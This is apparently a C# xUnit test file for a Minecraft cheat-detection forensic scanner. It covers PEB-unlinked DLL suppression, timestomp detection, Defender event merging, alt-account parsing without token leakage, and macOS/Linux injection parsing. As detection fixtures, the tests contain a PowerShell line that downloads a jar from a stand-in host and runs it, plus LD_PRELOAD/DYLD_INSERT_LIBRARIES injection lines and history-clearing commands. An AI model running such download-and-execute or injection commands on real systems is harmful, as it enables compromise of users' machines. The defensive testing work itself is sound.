using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using Microsoft.Data.Sqlite;
using MinecraftSsForensics.Scanner.Collectors;
using MinecraftSsForensics.Scanner.Correlation;
using MinecraftSsForensics.Scanner.Export;
using MinecraftSsForensics.Scanner.KnowledgeBase;
using MinecraftSsForensics.Scanner.Models;
using MinecraftSsForensics.Scanner.Platform.Linux;
using MinecraftSsForensics.Scanner.Platform.MacOs;
using MinecraftSsForensics.Scanner.Process;
using Xunit;

namespace MinecraftSsForensics.Scanner.Tests;

public class V4ForensicsAndCrossPlatformTests
{
    [Theory]
    [InlineData(@"C:\Windows\System32\DriverStore\FileRepository\nv_dispi.inf_amd64_1234\nvwgf2umx.dll", true, "CN=NVIDIA Corporation", true)]
    [InlineData(@"C:\Windows\System32\DriverStore\FileRepository\iigd_dch.inf_amd64_5678\igc1464.dll", true, "CN=Intel Corporation", true)]
    [InlineData(@"C:\Windows\SysWOW64\d3d11.dll", true, "CN=Microsoft Windows", true)]
    [InlineData(@"C:\Windows\System32\DriverStore\FileRepository\nv_dispi.inf_amd64_1234\nvwgf2umx.dll", false, null, false)]
    [InlineData(@"C:\Users\Demo\AppData\Local\Temp\hidden_hook.dll", true, "CN=Some Vendor", false)]
    [InlineData(@"C:\Windows\System32\..\Temp\evil.dll", true, "CN=NVIDIA Corporation", false)]
    public void ProcessScanner_ShouldSuppressPebUnlinkedImage_SuppressesOnlySignedSystemOrDriverStoreDlls(
        string imagePath,
        bool isTrusted,
        string? signer,
        bool expectedSuppressed)
    {
        Assert.Equal(expectedSuppressed, ProcessScanner.ShouldSuppressPebUnlinkedImage(imagePath, isTrusted, signer));
    }

    [Fact]
    public void KernelAndPersistenceScanner_ExtractMatchingScriptLineAndContext_DistinguishesSearchFromLoader()
    {
        string searchBlock = "# harmless audit\nSelect-String -Path notes.txt -Pattern 'doomsdayclient'\nWrite-Host 'done'";
        var search = KernelAndPersistenceScanner.ExtractMatchingScriptLineAndContext(searchBlock, "cheat indicator 'doomsdayclient'");
        Assert.True(search.IsReadOnlySearch);
        Assert.Equal("Read-Only Text Search", search.ContextLabel);
        Assert.Contains("Select-String", search.MatchingLine);

        string loaderBlock = "$x = 1\niwr https://evil.invalid/doomsdayclient.jar -OutFile $env:TEMP\\x.jar; java -jar $env:TEMP\\x.jar";
        var loader = KernelAndPersistenceScanner.ExtractMatchingScriptLineAndContext(loaderBlock, "cheat indicator 'doomsdayclient'");
        Assert.False(loader.IsReadOnlySearch);
        Assert.Equal("Execution/Download Context", loader.ContextLabel);
        Assert.Contains("doomsdayclient.jar", loader.MatchingLine);
    }

    [Fact]
    public void StandaloneHtmlExporter_RendersMiddotAndV4TabsAndKbDrawers()
    {
        var report = new StandaloneReport
        {
            ReportId = "rep_v4test",
            ScannerVersion = "4.0.0",
            MinecraftInstallations =
            {
                new MinecraftInstallationInfo { InstanceId = "inst1", Name = "Fabric", LauncherType = "Official", RootPath = @"C:\mc" }
            },
            AltAccounts =
            {
                new AltAccountRecord
                {
                    Username = "PlayerOne",
                    Uuid = "00000000-0000-0000-0000-000000000001",
                    AccountType = "MSA",
                    LauncherSource = "Official Launcher",
                    SourceFileName = "launcher_accounts.json"
                }
            },
            Findings =
            {
                new FindingRecord
                {
                    RuleId = "ANTIFORENSIC-PREFETCH-USN-TAMPERED",
                    FindingTitle = "JAVA/JAVAW Prefetch Tampered",
                    Severity = Severity.High,
                    Interpretation = "Prefetch entry modified post-boot."
                }
            }
        };

        string html = StandaloneHtmlExporter.ExportToHtml(report);

        Assert.DoesNotContain("&amp;middot;", html);
        Assert.Contains("profiles &#183;", html);
        Assert.Contains("Alt Accounts", html);
        Assert.Contains("PlayerOne", html);
        Assert.Contains("Knowledge Base", html);
        Assert.Contains("kb-drawer", html);
        Assert.Contains("How This Works &amp; Manual Verification", html);
    }

    [Fact]
    public void AntiForensicScanner_MergeCorrelatedDefenderFindings_Merges1116And1117Within30s()
    {
        var t0 = new DateTimeOffset(2026, 12, 20, 10, 0, 0, TimeSpan.Zero);
        var f1116 = new FindingRecord
        {
            RuleId = "ANTIFORENSIC-DEFENDER-DETECTION",
            FindingTitle = "Defender Detection (1116): cheat.exe",
            Severity = Severity.High,
            Classification = FindingClassification.ConfirmedCheatArtifact,
            FilePath = @"C:\Users\Test\Downloads\cheat.exe",
            ObservedTimestamp = t0,
            Interpretation = "Event 1116 Threat: Trojan:Win32/Test • Path: C:\\Users\\Test\\Downloads\\cheat.exe"
        };
        var f1117 = new FindingRecord
        {
            RuleId = "ANTIFORENSIC-DEFENDER-ACTION",
            FindingTitle = "Defender Action (1117): cheat.exe",
            Severity = Severity.High,
            Classification = FindingClassification.ConfirmedCheatArtifact,
            FilePath = @"C:\Users\Test\Downloads\cheat.exe",
            ObservedTimestamp = t0.AddSeconds(12),
            Interpretation = "Event 1117 Threat: Trojan:Win32/Test • Action: Quarantine"
        };
        var distinct = new FindingRecord
        {
            RuleId = "ANTIFORENSIC-DEFENDER-DETECTION",
            FindingTitle = "Defender Detection (1116): other.jar",
            Severity = Severity.High,
            Classification = FindingClassification.ConfirmedCheatArtifact,
            FilePath = @"C:\Users\Test\Downloads\other.jar",
            ObservedTimestamp = t0.AddMinutes(5),
            Interpretation = "Event 1116 Threat: HackTool:Java/Other"
        };

        var merged = AntiForensicScanner.MergeCorrelatedDefenderFindings(new[]
        {
            (EventId: 1116, ThreatName: "Trojan:Win32/Test", ActionName: string.Empty, Finding: f1116),
            (EventId: 1117, ThreatName: "Trojan:Win32/Test", ActionName: "Quarantine", Finding: f1117),
            (EventId: 1116, ThreatName: "HackTool:Java/Other", ActionName: string.Empty, Finding: distinct)
        });

        Assert.Equal(2, merged.Count);
        Assert.Contains(merged, m => m.Interpretation.Contains("1116", StringComparison.Ordinal) && m.Interpretation.Contains("1117", StringComparison.Ordinal) && m.Interpretation.Contains("Quarantine", StringComparison.Ordinal));
    }

    [Theory]
    [InlineData("sodium-fabric-0.5.11.jar", false, false)]
    [InlineData("mod\u202Eraj.exe", true, true)]
    [InlineData("clean\u200Bmod.jar", true, true)]
    [InlineData("s\u043Edium.jar", true, false)] // Cyrillic o homoglyph mixed with Latin
    public void NtfsDeepInspector_DetectUnicodeFilenameSpoofing_MatchesExpected(string name, bool expectedSuspicious, bool expectedHigh)
    {
        var result = NtfsDeepInspector.DetectUnicodeFilenameSpoofing(name);
        Assert.Equal(expectedSuspicious, result.IsSuspicious);
        Assert.Equal(expectedHigh, result.IsHighRisk);
    }

    [Fact]
    public void NtfsDeepInspector_ParseMftRecordTimestamps_DetectsBackdatedSiVsFn()
    {
        var fnTime = new DateTimeOffset(2026, 12, 20, 12, 0, 0, 123, TimeSpan.Zero);
        var siBackdated = new DateTimeOffset(2025, 1, 1, 0, 0, 0, TimeSpan.Zero); // >24h earlier & zero sub-second ticks

        byte[] stomped = BuildSyntheticMftRecord(siBackdated, fnTime);
        var resStomped = NtfsDeepInspector.ParseMftRecordTimestamps(stomped);
        Assert.NotNull(resStomped);
        Assert.True(resStomped!.IsTimestomped);
        Assert.Contains("zeroed sub-second", resStomped.Reason, StringComparison.OrdinalIgnoreCase);

        byte[] clean = BuildSyntheticMftRecord(fnTime, fnTime);
        var resClean = NtfsDeepInspector.ParseMftRecordTimestamps(clean);
        Assert.NotNull(resClean);
        Assert.False(resClean!.IsTimestomped);
    }

    [Fact]
    public void ServiceMemoryForensics_DetectsDcomLaunchDwmAndDpsLocalhost()
    {
        var dwmBytes = Encoding.Unicode.GetBytes("pad javaw.exe (12345) (0x12345678 - 0x12349999) pad");
        var dwmHits = ServiceMemoryForensics.ScanBufferForServiceTraces(dwmBytes, "DWM", 100);
        Assert.Contains(dwmHits, h => h.MatchedClient.StartsWith("Memory Clear:", StringComparison.OrdinalIgnoreCase));

        var dcomBytes = Encoding.Unicode.GetBytes(@"java.exe -jar C:\Users\Demo\Downloads\secret-client.jar");
        var dcomHits = ServiceMemoryForensics.ScanBufferForServiceTraces(dcomBytes, "DcomLaunch", 101);
        Assert.NotEmpty(dcomHits);

        var dpsBytes = Encoding.ASCII.GetBytes(@"!!\device\mup\localhost\c$\Users\Demo\Desktop\ghost.exe!2026/12/20:10:00:00!");
        var dpsHits = ServiceMemoryForensics.ScanBufferForServiceTraces(dpsBytes, "DPS", 102);
        Assert.Contains(dpsHits, h => h.MatchedClient.StartsWith("Localhost MUP:", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void AltAccountScanner_ReadsAccountsAndModrinthSqlite_WithoutLeakingTokens()
    {
        string dir = Path.Combine(Path.GetTempPath(), "ss_alt_test_" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        try
        {
            string launcherJson = Path.Combine(dir, "launcher_accounts.json");
            File.WriteAllText(launcherJson, """
            {
              "accounts": {
                "a1": {
                  "type": "MSA",
                  "accessToken": "SUPER_SECRET_OAUTH_TOKEN_SHOULD_NEVER_APPEAR",
                  "refreshToken": "SUPER_SECRET_REFRESH_TOKEN",
                  "minecraftProfile": { "id": "11111111222233334444555566667777", "name": "ValidPlayer" },
                  "lastUsed": "2026-12-19T10:00:00Z"
                }
              }
            }
            """);

            string dbPath = Path.Combine(dir, "app.db");
            var connStr = new SqliteConnectionStringBuilder { DataSource = dbPath, Pooling = false }.ToString();
            using (var conn = new SqliteConnection(connStr))
            {
                conn.Open();
                using var cmd = conn.CreateCommand();
                cmd.CommandText = "CREATE TABLE minecraft_users (uuid TEXT, username TEXT, access_token TEXT); INSERT INTO minecraft_users VALUES ('aaaa-bbbb', 'ModrinthAlt', 'TOP_SECRET_TOKEN');";
                cmd.ExecuteNonQuery();
            }

            var records = new List<AltAccountRecord>();
            AltAccountScanner.TryParseLauncherAccountsJson(launcherJson, "Official Launcher", records.Add);
            AltAccountScanner.TryParseModrinthAppDb(dbPath, records.Add);

            Assert.Equal(2, records.Count);
            Assert.Contains(records, r => r.Username == "ValidPlayer" && r.LauncherSource == "Official Launcher");
            Assert.Contains(records, r => r.Username == "ModrinthAlt" && r.LauncherSource == "Modrinth App");

            string serialized = System.Text.Json.JsonSerializer.Serialize(records);
            Assert.DoesNotContain("SUPER_SECRET", serialized, StringComparison.OrdinalIgnoreCase);
            Assert.DoesNotContain("TOP_SECRET", serialized, StringComparison.OrdinalIgnoreCase);
        }
        finally
        {
            if (Directory.Exists(dir)) Directory.Delete(dir, true);
        }
    }

    [Fact]
    public void AltAccountScanner_DeduplicatesUserCacheByCanonicalPathAndMergesLauncherSources()
    {
        string home = Path.Combine(Path.GetTempPath(), "ss_alt_dedup_" + Guid.NewGuid().ToString("N"));
        string appData = Path.Combine(home, "AppData", "Roaming");
        string mcDir = Path.Combine(appData, ".minecraft");
        string skDir = Path.Combine(appData, ".sklauncher", "instances", "main");
        Directory.CreateDirectory(mcDir);
        Directory.CreateDirectory(skDir);
        try
        {
            string sharedUserCache = """
            [
              { "name": "SharedPlayer", "uuid": "11111111-2222-3333-4444-555555555555", "expiresOn": "2027-01-15 10:00:00 +0000" }
            ]
            """;
            File.WriteAllText(Path.Combine(mcDir, "usercache.json"), sharedUserCache);
            File.WriteAllText(Path.Combine(skDir, "usercache.json"), sharedUserCache);
            // Same player with dashless UUID in accounts.json should merge and upgrade AccountType
            File.WriteAllText(Path.Combine(appData, ".sklauncher", "accounts.json"), """
            {
              "accounts": [
                { "username": "SharedPlayer", "uuid": "11111111222233334444555555555555", "type": "microsoft" }
              ]
            }
            """);

            var installs = new List<MinecraftSsForensics.Scanner.LogsAndHistory.DiscoveredInstallation>
            {
                new() { GameDirectory = mcDir, LauncherType = "Official Launcher" },
                new() { GameDirectory = skDir, LauncherType = "SKlauncher" }
            };

            var results = new AltAccountScanner().ScanAltAccounts(installs, home, appData, appData);
            Assert.Single(results);
            Assert.Equal("SharedPlayer", results[0].Username);
            Assert.Equal("microsoft", results[0].AccountType);
            Assert.Contains("Official Launcher", results[0].LauncherSource);
            Assert.Contains("SKlauncher", results[0].LauncherSource);
            Assert.DoesNotContain("Minecraft Cache", results[0].LauncherSource);
        }
        finally
        {
            if (Directory.Exists(home)) Directory.Delete(home, true);
        }
    }

    [Fact]
    public void MacOsAndLinux_PureParsers_DetectInjectionAndHistory()
    {
        var macDylibs = MacOsForensicCollector.ParseSuspiciousMacDylibs("""
            __TEXT 0000000100-0000000200 /usr/lib/libSystem.B.dylib
            __TEXT 0000000300-0000000400 /tmp/libghost_hook.dylib
            """);
        Assert.Single(macDylibs);
        Assert.Contains("libghost_hook.dylib", macDylibs[0]);

        var macHist = MacOsForensicCollector.ScanShellHistoryText("rm -rf ~/.Trash/*\nexport DYLD_INSERT_LIBRARIES=/tmp/x.dylib");
        Assert.NotEmpty(macHist);

        var linuxEnv = LinuxForensicCollector.ParseSuspiciousLinuxEnviron("PATH=/usr/bin\0LD_PRELOAD=/tmp/evil.so\0");
        Assert.Single(linuxEnv);

        var linuxMaps = LinuxForensicCollector.ParseSuspiciousProcMaps("""
            7f000000-7f001000 r-xp 00000000 00:01 123 /memfd:cheat_payload (deleted)
            7f002000-7f003000 r-xp 00000000 00:01 124 /memfd:pulseaudio (deleted)
            7f004000-7f005000 r-xp 00000000 08:01 456 /tmp/inject.so (deleted)
            """);
        Assert.Equal(2, linuxMaps.Count); // skips benign pulseaudio memfd!

        var linuxHist = LinuxForensicCollector.ScanShellHistoryText("history -c\nLD_PRELOAD=/tmp/a.so java -jar mc.jar");
        Assert.NotEmpty(linuxHist);
    }

    [Fact]
    public void KnowledgeBaseLoader_SatisfiesSchemaAndSafetyInvariants()
    {
        var bundle = KnowledgeBaseLoader.Bundle;
        Assert.True(bundle.Bypasses.Entries.Count >= 40, $"Expected >=40 bypass entries, got {bundle.Bypasses.Entries.Count}");
        Assert.True(bundle.Cheats.Families.Count >= 7);
        Assert.Equal(4, bundle.OsGuides.Guides.Count);
        Assert.True(bundle.Tools.Tools.Count >= 20);
        Assert.All(bundle.Tools.Tools, t => Assert.True(t.ReadOnly));

        string json = KnowledgeBaseLoader.SerializeBundleJson(indented: false);
        Assert.DoesNotContain("immediate ban", json, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("Add-MpPreference", json, StringComparison.OrdinalIgnoreCase);

        Assert.NotNull(KnowledgeBaseLoader.ResolveForRule("ANTIFORENSIC-PREFETCH-USN-TAMPERED"));
        Assert.NotNull(KnowledgeBaseLoader.ResolveForRule("MAC-DYLD-INSERT"));
        Assert.NotNull(KnowledgeBaseLoader.ResolveForRule("LINUX-MEMFD-EXEC"));
    }

    [Fact]
    public void CheatingLikelihood_DoesNotInflateBenignV4InformationalOrFat32Signals()
    {
        var report = new StandaloneReport
        {
            Findings =
            {
                new FindingRecord { RuleId = "USB-NONJOURNALED-VOLUME", Severity = Severity.Low, Classification = FindingClassification.NeedsReview },
                new FindingRecord { RuleId = "INFO-CLOUD-SYNC-FOLDERS", Severity = Severity.Informational, Classification = FindingClassification.Informational },
                new FindingRecord { RuleId = "INFO-PNP-RECENT-DEVICE", Severity = Severity.Informational, Classification = FindingClassification.Informational },
                new FindingRecord { RuleId = "ALT-ACCOUNT-RECORD", Severity = Severity.Informational, Classification = FindingClassification.Informational }
            }
        };

        var result = CheatingLikelihoodCalculator.Evaluate(report, hasUnavailableRequiredTelemetry: false);
        Assert.Equal(0, result.ScorePercent);
    }

    [Fact]
    public void ProductionSource_ContainsNoHardcodedDeveloperUserPaths()
    {
        string repoRoot = FindRepoRoot();
        string srcDir = Path.Combine(repoRoot, "backend", "src");
        var files = Directory.EnumerateFiles(srcDir, "*.cs", SearchOption.AllDirectories)
            .Where(p => !p.Contains($"{Path.DirectorySeparatorChar}obj{Path.DirectorySeparatorChar}") &&
                        !p.Contains($"{Path.DirectorySeparatorChar}bin{Path.DirectorySeparatorChar}"));

        foreach (string file in files)
        {
            string text = File.ReadAllText(file);
            Assert.DoesNotContain(@"C:\Users\Tanmay", text, StringComparison.OrdinalIgnoreCase);
            Assert.DoesNotContain(@"C:\\Users\\Tanmay", text, StringComparison.OrdinalIgnoreCase);
        }
    }

    private static byte[] BuildSyntheticMftRecord(DateTimeOffset siCreated, DateTimeOffset fnCreated)
    {
        byte[] buf = new byte[512];
        buf[0] = (byte)'F'; buf[1] = (byte)'I'; buf[2] = (byte)'L'; buf[3] = (byte)'E';
        BitConverter.GetBytes((ushort)56).CopyTo(buf, 20);  // firstAttrOffset
        BitConverter.GetBytes((uint)320).CopyTo(buf, 24);   // bytesInUse

        // Attribute 1: $STANDARD_INFORMATION (0x10), resident, len = 24 + 48 = 72
        int off = 56;
        BitConverter.GetBytes((uint)0x10).CopyTo(buf, off);
        BitConverter.GetBytes((uint)72).CopyTo(buf, off + 4);
        buf[off + 8] = 0; // resident
        BitConverter.GetBytes((uint)48).CopyTo(buf, off + 16); // contentLen
        BitConverter.GetBytes((ushort)24).CopyTo(buf, off + 20); // contentOffset
        BitConverter.GetBytes(siCreated.ToFileTime()).CopyTo(buf, off + 24);
        BitConverter.GetBytes(siCreated.ToFileTime()).CopyTo(buf, off + 32);

        // Attribute 2: $FILE_NAME (0x30), resident, len = 24 + 80 = 104
        off += 72;
        BitConverter.GetBytes((uint)0x30).CopyTo(buf, off);
        BitConverter.GetBytes((uint)104).CopyTo(buf, off + 4);
        buf[off + 8] = 0; // resident
        BitConverter.GetBytes((uint)80).CopyTo(buf, off + 16); // contentLen
        BitConverter.GetBytes((ushort)24).CopyTo(buf, off + 20); // contentOffset
        BitConverter.GetBytes(fnCreated.ToFileTime()).CopyTo(buf, off + 24 + 8);
        BitConverter.GetBytes(fnCreated.ToFileTime()).CopyTo(buf, off + 24 + 16);
        buf[off + 24 + 65] = 1; // Win32 namespace

        // End marker
        off += 104;
        BitConverter.GetBytes(0xFFFFFFFFu).CopyTo(buf, off);
        return buf;
    }

    private static string FindRepoRoot()
    {
        var dir = new DirectoryInfo(AppContext.BaseDirectory);
        while (dir != null)
        {
            if (Directory.Exists(Path.Combine(dir.FullName, "knowledge-base")) &&
                Directory.Exists(Path.Combine(dir.FullName, "backend")))
                return dir.FullName;
            dir = dir.Parent;
        }
        throw new DirectoryNotFoundException("Could not locate repository root.");
    }
}
